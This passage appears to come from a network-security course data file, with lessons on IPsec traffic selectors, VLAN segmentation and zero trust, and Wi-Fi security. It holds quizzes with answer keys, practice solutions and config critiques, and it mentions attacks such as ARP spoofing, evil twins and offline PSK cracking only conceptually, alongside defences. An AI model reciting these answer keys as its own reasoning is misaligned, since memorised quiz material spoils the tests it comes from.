            "step3": "Phase 1 and selectors are verified good. Finish the diagnosis: for each flow, state tunneled or not, and name the artifact line that decides; (a) 10.10.5.9 to 10.20.2.1; (b) 10.10.5.9 to 10.21.0.1; (c) 10.30.1.1 to 10.20.2.1.",
            "step3sol": "(a) Tunneled; inside both selectors, rides CHILD SA {2}. (b) Not tunneled; 10.21.0.0/16 lies outside the installed right-side selector; add the subnet to rightsubnet and rekey. (c) Not tunneled; source 10.30.0.0/16 is outside leftsubnet, so the flow never even matches policy on the hub. Both failures are scope failures; no crypto was involved.",
            "blank": "Blank slate: three branch sites report intermittent 'tunnel up but the application times out'. Write the triage procedure; commands in order, and what each output line must say for you to escalate beyond the VPN team; that separates selector problems, routing problems and MTU problems in under ten minutes, with the evidence you attach at handoff."
          },
          "critique": {
            "brief": "A colleague 'simplifies' the hub config below, and branch traffic immediately breaks in one direction only; hub-to-branch works, branch-to-hub times out. Find the flaw.",
            "code": "conn site-to-site\n  left=198.51.100.10\n  leftsubnet=10.10.0.0/16\n  right=203.0.113.10\n  <span class=\"err\">rightsubnet=10.20.0.0/16\n  also=site-to-site-reverse   # \"covers the return direction\"</span>\n  keyexchange=ikev2\n  esp=aes256gcm16!\n  auto=start",
            "fix": "The flaw is believing selectors need a 'reverse' connection: traffic selectors are bidirectional by definition; 10.10/16 === 10.20/16 already covers flows both ways, and the extra conn definition only invites proposal conflicts. The broken assumption is that IPsec policy is directional like a firewall rule. The real one-way failure is a return-path problem on ONE side; the branch's route back to 10.10.0.0/16 or its internal firewall state; which no amount of duplicate conn definitions fixes; fix the branch's route or permit rule."
          },
          "intro": "<p>A <strong>VPN</strong> (Virtual Private Network) wraps traffic inside an encrypted tunnel across an untrusted network like the internet. Site-to-site VPNs commonly use <strong>IPsec</strong>, while modern peer-to-peer and remote access setups often use <strong>WireGuard</strong>. A tunnel being 'up' does not mean all traffic flows through it; only subnets listed in the traffic selectors enter the tunnel.</p>",
          "explain": "<div class=\"explain\"><h4>How IPsec builds a tunnel</h4><p>IPsec uses two main phases:</p><ul><li><strong>IKE (Control plane)</strong>: authenticates the two gateways (using certificates or pre-shared keys) and negotiates encryption keys safely.</li><li><strong>ESP / Child SA (Data plane)</strong>: encrypts and authenticates the actual packets moving between networks.</li></ul><h4>Traffic selectors and split tunneling</h4><p>The <strong>traffic selector</strong> (for example, <code>10.10.0.0/16 === 10.20.0.0/16</code>) defines exactly which subnets are allowed inside the tunnel. Traffic for any other subnet (like <code>10.30.0.0/16</code>) will not enter the tunnel even if the VPN status says <code>ESTABLISHED</code>. <strong>Split tunneling</strong> sends only corporate subnets over the VPN and sends regular web traffic straight to the internet; <strong>full tunneling</strong> routes everything through HQ.</p><h4>Common traps</h4><ul><li>Setting <code>rightsubnet=0.0.0.0/0</code> on a site-to-site link accidentally routes all traffic through the peer and breaks local access or creates huge blast radius.</li><li>Always check both the IKE state AND the installed Child SA selectors when debugging a VPN outage.</li></ul></div>",
          "simple": {
            "title": "Encrypted tunnel",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">SITE A</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">TUNNEL</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">SITE B</text></svg>"
          },
          "artifact": {
            "caption": "strongSwan ipsec.conf + ipsec statusall",
            "type": "terminal",
            "body": "# /etc/ipsec.conf; hub to branch\nconn site-to-site\n  left=198.51.100.10\n  leftsubnet=10.10.0.0/16\n  right=203.0.113.10\n  rightsubnet=10.20.0.0/16\n  keyexchange=ikev2\n  esp=aes256gcm16-sha256!\n  auto=start\n\n# ipsec statusall (excerpt)\nsite-to-site[1]: ESTABLISHED 4 minutes ago, 198.51.100.10...203.0.113.10\nsite-to-site[1]: IKEv2: AES_CBC-256/HMAC_SHA2_256_128/PRF_HMAC_SHA2_256\n<span class=\"hl\">site-to-site{2}:  INSTALLED, TUNNEL, ESP in/out SPIs: c4a19e02/7d31b8af\nsite-to-site{2}:  10.10.0.0/16 === 10.20.0.0/16</span>",
            "notes": "<p><span class=\"an\">Read</span>Phase 1 (IKE SA) is up, phase 2 (CHILD SA) installed with matching traffic selectors <code>10.10.0.0/16 === 10.20.0.0/16</code>. Anything outside those selectors <strong>never enters the tunnel</strong>; the most common site-to-site failure is a missing subnet in exactly this line.</p>"
          },
          "recall": "IKE authenticates peers and builds keys; Child SAs carry traffic only for the subnets listed in the traffic selectors.",
          "quiz": [
            {
              "q": "Branch users reach the file server at 10.20.5.30 through the VPN, but nothing in 10.21.0.0/16 responds. What does the artifact show?",
              "o": [
                "Phase 1 uses AES-CBC, which the branch gateway rejects",
                "10.21.0.0/16 falls outside the installed selector 10.20.0.0/16, so it never enters the tunnel",
                "The ESP SPI c4a19e02 expired and needs a rekey",
                "auto=start only installs one CHILD SA per daemon"
              ],
              "a": 1,
              "why": "The statusall line is the ground truth: only 10.20.0.0/16 is covered. Add the subnet to rightsubnet and rekey.",
              "d": {
                "0": "Phase 1 clearly SUCCEEDED; ESTABLISHED is the artifact's first word, and a rejected proposal leaves no IKE SA at all. The symptom is 'some subnets work and others do not', which is a scope signature, not a cipher signature.",
                "2": "SPIs are per-CHILD-SA identifiers, not countdown timers; they persist for the SA's lifetime and are replaced wholesale at rekey. Traffic silence with a healthy SA points at selectors or routing, not SPI expiry.",
                "3": "auto=start initiates the connection when the daemon starts; it neither caps CHILD SAs nor parses selectors; multiple numbered CHILD SAs per conn are normal and visible in the artifact itself."
              }
            },
            {
              "q": "Remote users connect with split tunneling; corporate subnets only, everything else out their local link. What is the actual risk?",
              "o": [
                "IKE phase 2 rekeys twice as often on split tunnels",
                "Traffic to non-corporate destinations bypasses corporate egress controls and monitoring",
                "ESP packets become visible to home-router firewalls",
                "Client certificates must be reissued for each split route"
              ],
              "a": 1,
              "why": "Split tunneling trades convenience for loss of visibility and control over the client's other traffic; a policy decision, not a bug.",
              "d": {
                "0": "Split tunnels typically rekey LESS often; fewer interesting-traffic matches means less renegotiation; and rekey cadence is an engineering artifact, not a risk statement. Name the surface that actually escapes control: which flows skip corporate egress?",
                "2": "ESP visibility to local firewalls is true of full-tunnel clients too; it is a constant of the technology, not a delta introduced by splitting. Options that describe no change are not answers.",
                "3": "Certificates authenticate the client to the concentrator and are untouched by which routes the OS installs; route policy and credential lifecycle live on different layers. Do not couple them."
              }
            },
            {
              "q": "An auditor asks what IKE phase 1 and phase 2 each accomplish on your gateway. Correct answer:",
              "o": [
                "Phase 1 encrypts user data; phase 2 authenticates the gateways",
                "Phase 1 authenticates the gateways and builds the secure control channel; phase 2 negotiates the CHILD SAs that carry traffic",
                "Phase 1 negotiates ESP SPIs; phase 2 validates certificates",
                "Phase 1 handles IPv4 selectors; phase 2 handles IPv6"
              ],
              "a": 1,
              "why": "IKE SA (phase 1) is the authenticated control channel; the CHILD SAs negotiated inside it carry the actual data.",
              "d": {
                "0": "That swaps the phases' jobs: phase 1 IS the authentication step, and user data never transits the phase-1 control channel. Remember the order; prove who you are, then negotiate what to carry.",
                "2": "ESP SPIs appear in phase 2's CHILD SAs and certificates are validated during phase 1; this option exchanges the two phases' outputs. Each phase has exactly one deliverable; pair them correctly.",
                "3": "Selectors are address sets carried identically for IPv4 and IPv6; IKEv2 does not split its work by protocol family. Nothing in the phase structure differs by address family."
              }
            },
            {
              "q": "IKE phase 1 in the artifact authenticated the gateways and derived keys without any secret crossing the internet. That trick is the key-exchange you met in l1 crypto: two parties compute the same secret from public messages. State the property that makes an eavesdropper's job hopeless here, and what IKE adds on top of the raw exchange.",
              "o": [
                "The exchange is encrypted with the ESP algorithm, so eavesdroppers see only ciphertext",
                "Diffie-Hellman lets both sides derive the same secret from public values alone, and IKEv2 adds ephemeral one-time exponents plus authentication of the exchange; fresh, verified keys the observer cannot precompute",
                "DH works because both gateways were pre-configured with the same PSK",
                "The exchange RSA-encrypts the session key, so only private-key holders can read the transcript"
              ],
              "a": 1,
              "why": "The core is the DH property: public values in, shared secret out, and the discrete-log gap makes recovery infeasible. IKEv2 layers ephemeral exponents (forward secrecy; a later key compromise does not decrypt past captures) and cryptographic authentication of the whole exchange via certificates, which is what blocks an active attacker in the middle, not just a listener.",
              "d": {
                "0": "ESP encryption happens AFTER the keys exist; it cannot protect the negotiation that creates them. The chicken-and-egg order is the tell: key exchange must stand on its own cryptographic legs before any tunnel exists.",
                "2": "A PSK is one AUTHENTICATION option within IKE, not the basis of the exchange; and with certificates (the artifact's recommended setup) no PSK exists at all. Keep key agreement and peer authentication as separate questions.",
                "3": "That describes an encrypt-and-send design, not DH: it would require distributing private keys to every gateway and provides no forward secrecy from ephemeral material. The lesson's phrase: derive, do not transmit."
              }
            }
          ]
        },
        {
          "id": "segmentation",
          "title": "Segmentation, VLANs & zero trust basics",
          "mins": 12,
          "puzzle": {
            "q": "An engineer defends the artifact's guest rule: 'Guests are on VLAN 30, and VLANs are isolated by definition; they can only reach the L3 firewall.' You then trace a guest packet to 10.1.10.53:445 and watch it connect to a corp file server. His statement is true and your trace is true. Which word in his sentence is doing no work at all; and what actually decided the connection?",
            "hint": "Isolation is a claim about layer 2; your traced connection crossed layer 3; ask which device authorized it, and under whose policy.",
            "answer": "'Isolated' describes only the layer-2 separation: guests cannot switch frames or ARP directly into VLAN 10. But ALL inter-VLAN traffic is supposed to cross the L3 firewall; that is the design; and the firewall's 'permit ip guest to corp any' line affirmatively authorized the traced connection. The segmentation value lives in the policy line, not the VLAN tag; his argument is true and proves nothing about reachability."
          },
          "analogy": {
            "model": "Segmentation is an office building where each floor is a different company: the elevator (the L3 firewall) opens between floors only for listed pairs of companies, and the receptionist checks every rider against the list.",
            "breaks": "The badge list says nothing about what a visitor does INSIDE a floor; east-west traffic within a segment is wide open, which is exactly how ransomware that lands on one workstation owns the rest of the floor regardless of how good the elevator policy is. And the metaphor quietly assumes exactly one elevator: every forgotten router-on-a-stick, wireless bridge or flat link between floors is a second elevator whose receptionist checks nobody."
          },
          "practice": {
            "worked": "Audit the artifact bottom-up: VLANs 10/20/30/99 exist and are populated; the switch half of the claim holds. Policy line 1: corp to mgmt, all protocols; plausible for admins but broad. Line 2: IoT to one DNS host, UDP 53 only; the model citizen. Line 3: guest to corp, any port, any host; the finding. Narrate the traced guest packet: which line matched, what it authorized, and what the same packet would have hit under a default-deny policy.",
            "step2": "You may rewrite exactly ONE policy line to cut ransomware blast radius the most, preserving: corp users reach mgmt, IoT reaches corp DNS, guests reach only the guest portal at 10.1.10.20:443. Which line, and what does it become?",
            "step2sol": "Line 3 becomes 'permit tcp 10.1.30.0/24 host 10.1.10.20 eq 443' followed by an explicit deny-and-log for the rest of guest-to-corp. Blast radius shrinks because a compromised guest host can no longer scan or exploit any corp host; the previous any/any line was the flat network wearing a VLAN costume.",
            "step3": "The guest fix is merged and verified. Finish the audit: classify each remaining rule as scoped or over-broad, and for the over-broad ones state the least-privilege replacement; (a) corp to mgmt 'permit ip any'; (b) IoT to DNS; (c) an implicit any/any permit at the end of the ACL, if present.",
            "step3sol": "(a) Over-broad; corp-to-mgmt should name the admin subnet and the management ports (22/443/3389), not every protocol to every mgmt host. (b) Scoped; leave it, and consider logging its hits as a baseline. (c) An implicit or explicit trailing any/any silently authorizes every flow you never listed; replace it with an explicit deny-and-log so unmatched flows become visible events instead of silent successes.",
            "blank": "Blank slate: you inherit a 12-VLAN campus with a 400-line inter-VLAN policy nobody has reviewed in three years. Write the procedure; evidence to collect, how to infer required flows from observed traffic, and the rollout order with verification gates; that moves the policy from any/any to least-privilege without an outage, ending with the proof that new rules match real traffic before you enforce them."
          },
          "critique": {
            "brief": "A vendor pitches this 'zero trust upgrade' for the artifact's network. It survives the first budget meeting. Find the conceptual flaw before it survives the second.",
            "code": "# Proposal: Zero-Trust Network Fabric v2\n1. Install fabric agent on all firewalls\n2. Enable microsegmentation between workloads\n3. <span class=\"err\">4. Create VLAN 40 \"zero-trust\" and move all servers into it</span>\n<span class=\"err\">5. Permit any/any INSIDE VLAN 40 for \"east-west freedom\"</span>\n6. Certify the environment as zero trust",
            "fix": "The flaw is steps 4 and 5: a new VLAN with any/any internal policy is segmentation theater; zero trust is defined by per-flow authentication and least-privilege authorization, not by the count of VLANs. The broken assumption is that MOVING workloads changes trust; trust follows the policy between them, and any/any inside the zone recreates the flat network with extra hardware. Fix: keep the VLAN work only if operationally justified, but require identity-aware per-application permits inside the zone before the word zero trust appears in any document."
          },
          "intro": "<p><strong>Network segmentation</strong> splits a flat network into smaller zones (like corporate laptops, IoT devices, and guest Wi-Fi) so a breach in one zone cannot easily spread to the rest. <strong>VLANs</strong> separate Layer 2 broadcast traffic, while a Layer 3 firewall enforces which zones can talk. <strong>Zero Trust</strong> goes further: never trust a device just because it is inside the office network.</p>",
          "explain": "<div class=\"explain\"><h4>VLANs vs. firewall policy</h4><p>Putting guest Wi-Fi on VLAN 30 and corporate servers on VLAN 10 separates them at Layer 2 (switches). However, if the router or Layer 3 firewall between VLAN 30 and VLAN 10 has a permissive rule (like <code>allow any</code>), guests can still reach internal servers. VLANs create the lanes; firewall rules enforce the gates.</p><h4>Zero Trust basics</h4><p>Traditional perimeter security trusted everything inside the corporate LAN or VPN. <strong>Zero Trust</strong> replaces that with three simple rules: verify every user and device explicitly, grant least-privilege access per app, and assume the network could already be breached.</p><h4>Common traps</h4><ul><li>VLANs alone do not provide security if inter-VLAN routing is left wide open.</li><li>Zero Trust is an architecture (identity + device health + per-app policy), not a single appliance you plug in and forget.</li></ul></div>",
          "simple": {
            "title": "Zone boundary",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">GUEST</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">FIREWALL</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">CORP</text></svg>"
          },
          "artifact": {
            "caption": "sw1# show vlan brief + inter-VLAN policy",
            "type": "terminal",
            "body": "sw1# show vlan brief\nVLAN  Name        Status    Ports\n10    corp        active    Gi1/0/1-24\n20    iot         active    Gi1/0/25-40\n<span class=\"hl\">30    guest       active    Gi1/0/41-46</span>\n99    mgmt        active    Gi1/0/47-48\n\n# L3 firewall inter-VLAN policy (excerpt)\npermit ip 10.1.10.0/24 10.1.99.0/24      # corp -&gt; mgmt\npermit udp 10.1.20.0/24 10.1.10.53/32 53 # iot -&gt; corp DNS only\n<span class=\"err\">permit ip 10.1.30.0/24 10.1.10.0/24     # guest -&gt; corp: any port, any host</span>",
            "notes": "<p><span class=\"an\">Read</span>The VLANs exist, but the policy between them barely does: guests reach <strong>every corp host on every port</strong>. Segmentation is a policy claim, not a switch feature; the permit line is where it is tested.</p>"
          },
          "diagram": {
            "title": "Inter-VLAN traffic must traverse the L3 firewall",
            "svg": "<svg viewBox=\"0 0 720 220\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"20\" width=\"150\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"95\" y=\"45\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">VLAN10 corp</text><rect x=\"20\" y=\"90\" width=\"150\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"95\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">VLAN20 iot</text><rect x=\"20\" y=\"160\" width=\"150\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"95\" y=\"185\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">VLAN30 guest</text><line x1=\"170\" y1=\"40\" x2=\"300\" y2=\"85\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"300,85 289,84 294,77\" fill=\"hsl(217 32% 30%)\"/><line x1=\"170\" y1=\"110\" x2=\"300\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"300,100 290,96 290,105\" fill=\"hsl(217 32% 30%)\"/><line x1=\"170\" y1=\"180\" x2=\"300\" y2=\"115\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"300,115 290,119 295,124\" fill=\"hsl(217 32% 30%)\"/><rect x=\"300\" y=\"70\" width=\"170\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"385\" y=\"95\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">inter-VLAN firewall</text><text x=\"385\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">policy per flow</text><line x1=\"470\" y1=\"100\" x2=\"540\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"540,100 530,95 530,105\" fill=\"hsl(217 32% 30%)\"/><rect x=\"540\" y=\"70\" width=\"160\" height=\"60\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"620\" y=\"95\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">mgmt / servers</text><text x=\"620\" y=\"115\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">DNS, apps, DC</text></svg>"
          },
          "recall": "VLANs separate Layer 2 traffic; Layer 3 firewall rules enforce who can talk. Zero Trust verifies identity and need on every request, never trusting network location alone.",
          "quiz": [
            {
              "q": "Which line in the artifact most undermines the segmentation story?",
              "o": [
                "The corp -&gt; mgmt permit; management VLANs must never be reachable",
                "The guest -&gt; corp permit ip any; guests get unrestricted reach into every corp host",
                "The iot DNS-only rule; UDP 53 cannot carry exfiltration",
                "VLAN 99 existing; management VLANs are deprecated practice"
              ],
              "a": 1,
              "why": "The other two permits are scoped (DNS-only, or admin-to-mgmt); the guest rule is any/any and defeats the segment boundary.",
              "d": {
                "0": "Corp-to-mgmt reachability is a legitimate need, and the rule at least names two specific zones; its breadth is a tuning question, not a contradiction of the design. The finding must be the line whose scope contradicts the whole story.",
                "2": "'UDP 53 cannot carry exfiltration' is simply false; DNS tunneling is a classic channel; and the IoT rule is the best-scoped line in the policy. Never flag the model citizen as the finding.",
                "3": "A management VLAN is standard practice, not deprecated; the anti-pattern would be leaving it reachable from user zones without restriction. The existence of a segment is never itself the finding."
              }
            },
            {
              "q": "A flat 10.1.0.0/16 office network: ransomware on one workstation reaches file servers over SMB within minutes. Which change most slows lateral movement?",
              "o": [
                "Upgrade switch firmware to the latest LTS release",
                "Put servers in their own zone and allow SMB only from workstation subnets that need it",
                "Move the backbone to 10 Gbps with jumbo frames enabled",
                "Disable IPv6 and LLDP on all client workstations"
              ],
              "a": 1,
              "why": "Lateral movement rides on broad reachability; a server zone with scoped SMB rules removes the flat path. Throughput and protocol tweaks change nothing about reachability.",
              "d": {
                "0": "Firmware currency is good hygiene that changes nothing about reachability; the ransomware path is a NETWORK PATH, and the question asks which change narrows it.",
                "2": "Backbone speed and jumbo frames make lateral movement FASTER, not safer; throughput optimizations never touch the permit that allows the movement.",
                "3": "SMB over this path is IPv4, and disabling IPv6/LLDP estate-wide breaks services while leaving the flat /16 exactly as reachable. Reachability is the target; protocol noise is not."
              }
            },
            {
              "q": "Management asks what 'zero trust' changes about your guest-to-corp rule. Answer:",
              "o": [
                "Remove the firewall and rely on endpoint agents only",
                "Treat guest devices as untrusted regardless of VLAN; authenticate each session and authorize per application",
                "Encrypt all inter-VLAN traffic with IPsec so location stops mattering",
                "Collapse VLANs into one flat IPv6 network and microsegment later"
              ],
              "a": 1,
              "why": "Zero trust replaces location-based trust with per-session authentication and least-privilege authorization; the any/any permit becomes per-app grants.",
              "d": {
                "0": "Removing the firewall hands guest traffic to endpoint agents alone and abandons the boundary the whole design rests on; zero trust strengthens per-flow decisions; it does not delete the enforcement point.",
                "2": "IPsec between zones is transport hardening; an encrypted any/any permit is still any/any. The question asks what replaces LOCATION-based trust, and encryption is not authorization.",
                "3": "Collapsing segments while deferring microsegmentation moves backwards; less separation, same policy debt, now harder to unwind. Zero trust is an operating model you apply to the flows you have, not a future re-platforming."
              }
            },
            {
              "q": "In l1 networking you learned that hosts on one broadcast domain learn each other's MAC addresses by ARP, and that ARP replies are entirely unauthenticated. On the flat guest VLAN 30, one compromised guest sends a gratuitous ARP claiming the default gateway's IP and begins inspecting neighbors' traffic. Name the two l1 facts that combine to enable this, and the cleanest fix at THIS lesson's layer.",
              "o": [
                "ARP is unauthenticated and cached; the fix is DHCP snooping",
                "ARP is unauthenticated and broadcast-domain peers accept any reply; the fix is client isolation on the guest AP (no guest-to-guest frames at all) plus the L3 firewall policy scoping what reaches corp; removing the shared broadcast domain rather than policing it",
                "ARP requests are encrypted in transit; the fix is IPsec between guest endpoints",
                "ARP is a layer-3 protocol, so the fix is an L3 firewall ACL permitting only the gateway's MAC address"
              ],
              "a": 1,
              "why": "The root cause is unauthenticated ARP inside a shared broadcast domain; any peer can claim any IP. Client isolation deletes the peer relationship entirely (guests talk only to the gateway), and the inter-VLAN policy then scopes the remainder: a segmentation-layer answer to a layer-2 problem, which is the lesson's whole posture.",
              "d": {
                "0": "Half right on cause, wrong on fix: DHCP snooping guards DHCP lease assignments, not ARP replies; the matching switch feature is dynamic ARP inspection. And both leave guests sharing a broadcast domain, treating the symptom one packet at a time.",
                "2": "ARP is plain broadcast traffic with no encryption anywhere in the protocol; and IPsec between arbitrary guest endpoints is operationally absurd for a guest network. Check the layer: the attack lives below IP.",
                "3": "ARP is layer 2, and the L3 firewall only sees packets AFTER the spoofing has already redirected them; ACLs filter by address, never by who answered an ARP request. Fix the broadcast domain, not the routing above it."
              }
            }
          ]
        },
        {
          "id": "wireless",
          "title": "Wireless security",
          "mins": 10,
          "puzzle": {
            "q": "A consultant demonstrates 'SSID hiding is useless' at a client: the AP is configured with a hidden SSID (broadcast disabled), and sixty seconds later he reads the network name aloud from his own laptop; having never touched the AP config or joined the network. What did the laptop hear, and what does that prove about where the SSID 'secret' actually lives?",
            "hint": "Clients announce what they want before the AP ever answers; the name is in that announcement.",
            "answer": "He listened to probe requests: every client that has ever joined the network periodically broadcasts the SSID by name, in the clear, looking for it. Hiding removes the name from the AP's beacons but not from the air; it relocates the secret from one AP to every client device, while breaking fast roaming for legitimate users. The SSID was never a secret; it is an address, and obscurity is not a control."
          },
          "analogy": {
            "model": "WPA2-PSK is a house where every family member and every guest gets a copy of the same front-door key; WPA3-Enterprise is an office building where each person carries a personal badge that reception can revoke the moment they leave.",
            "breaks": "The key metaphor covers only door-opening: it says nothing about the EVIL TWIN, the stranger who parks a lookalike front door next door and quietly collects keys as people walk up; no key design prevents impersonation, which is why BSSID verification and 802.1X carry that load. And badges are not unforgeable identity either: an attacker who talks reception into enrolling a new badge walks in legitimately, so enrollment changes need monitoring just like key issuance."
          },
          "practice": {
            "worked": "Read the artifact scan as a defender: entry 1, CORP-SECURE, [WPA2-EAP-CCMP], -42 dBm; the known staff AP: strong, enterprise, expected. Entry 2, CORP-GUEST PSK at -67; the lobby guest AP, weaker because further away. Entry 3 is the story: same SSID as entry 2, DIFFERENT BSSID (9e:44:11:02:ab:71), -55 dBm (STRONGER), same channel 1. Narrate what a phone with auto-join does as its owner walks past, and which single field distinguishes friend from foe.",
            "step2": "You may change ONE thing about the guest AP's hostapd.conf to cut the guest-PSK blast radius, without touching CORP-SECURE or buying hardware. Which line, and what does it become; and which risk does it NOT address?",
            "step2sol": "Add 'ap_isolate=1' (client isolation) to the guest AP: guests can reach the internet but not each other, so a guest who knows the passphrase cannot attack other guests or pivot inward; the biggest blast-radius cut available at this layer. It does NOT address passphrase knowledge itself: the PSK still authenticates the network to clients, and a stronger/rotated passphrase is a separate (policy) control.",
            "step3": "Isolation is enabled. Finish the hardening review: for (a) staff devices and (b) the evil-twin risk, name the control you deploy and the evidence it leaves proving it worked.",
            "step3sol": "(a) Move staff to 802.1X/EAP against RADIUS; per-user identity, instant revocation on departure, per-user logs; evidence is the RADIUS accounting trail mapping logons to individuals. (b) Evil twins die at 802.1X (a clone cannot complete the EAP exchange without the RADIUS secret) and are FOUND by WIPS or scheduled site surveys; evidence is the survey report and the authentication-failure log from the clone's attempts.",
            "blank": "Blank slate: a three-floor office runs one WPA2-PSK for staff laptops and phones alike. Write the migration plan; phases, what each phase changes in AP config and client impact, and the rollback test; that moves staff to 802.1X and guests to an isolated PSK VLAN with zero helpdesk tickets on day one."
          },
          "critique": {
            "brief": "An admin submits this 'WPA3 upgrade' for the guest AP. The comment argues the passphrase no longer matters. Find the conceptual flaw.",
            "code": "ssid=CORP-GUEST\n<span class=\"err\">wpa=3</span>\nwpa_key_mgmt=SAE WPA-PSK   # transition mode\nrsn_pairwise=CCMP\nwpa_passphrase=welcome2026!\n# comment: \"SAE fixes offline cracking, so the passphrase can stay forever\"",
            "fix": "The flaw is the comment's logic under transition mode: with WPA-PSK still enabled, any client; including an attacker's cheap adapter; may connect using the PSK handshake and capture material for OFFLINE guessing of welcome2026!. SAE protects only the SAE exchanges; the AP advertises the weaker option, and the weakest accepted option defines the network's real security. The broken assumption is that supporting WPA3 upgrades the clients. Fix: keep transition mode only as long as legacy clients demand it, but treat the passphrase as still crackable; lengthen and rotate it, and set a deadline for dropping WPA-PSK."
          },
          "intro": "<p>Wi-Fi traffic travels through the air where anyone nearby can capture it. Home and guest networks use a single shared password (<strong>PSK</strong>), while corporate networks should use <strong>WPA2/WPA3-Enterprise (802.1X)</strong> so every user logs in with their own account or certificate. Hiding the Wi-Fi name (SSID) adds no real security.</p>",
          "explain": "<div class=\"explain\"><h4>Personal (PSK) vs. Enterprise (802.1X)</h4><ul><li><strong>WPA2/WPA3-Personal (PSK)</strong>: everyone shares one passphrase. If an employee leaves or the password leaks, you must change it on every device.</li><li><strong>WPA2/WPA3-Enterprise (802.1X/EAP)</strong>: each user authenticates against a central RADIUS server with their own credentials or certificate. You can revoke one person without touching anyone else.</li></ul><h4>Why WPA3-SAE is better than WPA2-PSK</h4><p>In WPA2-PSK, an attacker can capture the 4-way handshake in the air and crack the password offline on a fast GPU. <strong>WPA3-SAE</strong> prevents offline dictionary attacks by negotiating a fresh key exchange every time. However, running <strong>WPA2/WPA3 transition mode</strong> lets an attacker force clients to downgrade back to WPA2.</p><h4>Common traps</h4><ul><li>Hiding an SSID does not hide the network: client devices actively broadcast the SSID in probe requests when searching for it.</li><li>Weak shared passwords on a lobby AP (like <code>welcome2026!</code>) are cracked in seconds if WPA2-PSK is enabled.</li></ul></div>",
          "simple": {
            "title": "Per-user auth",
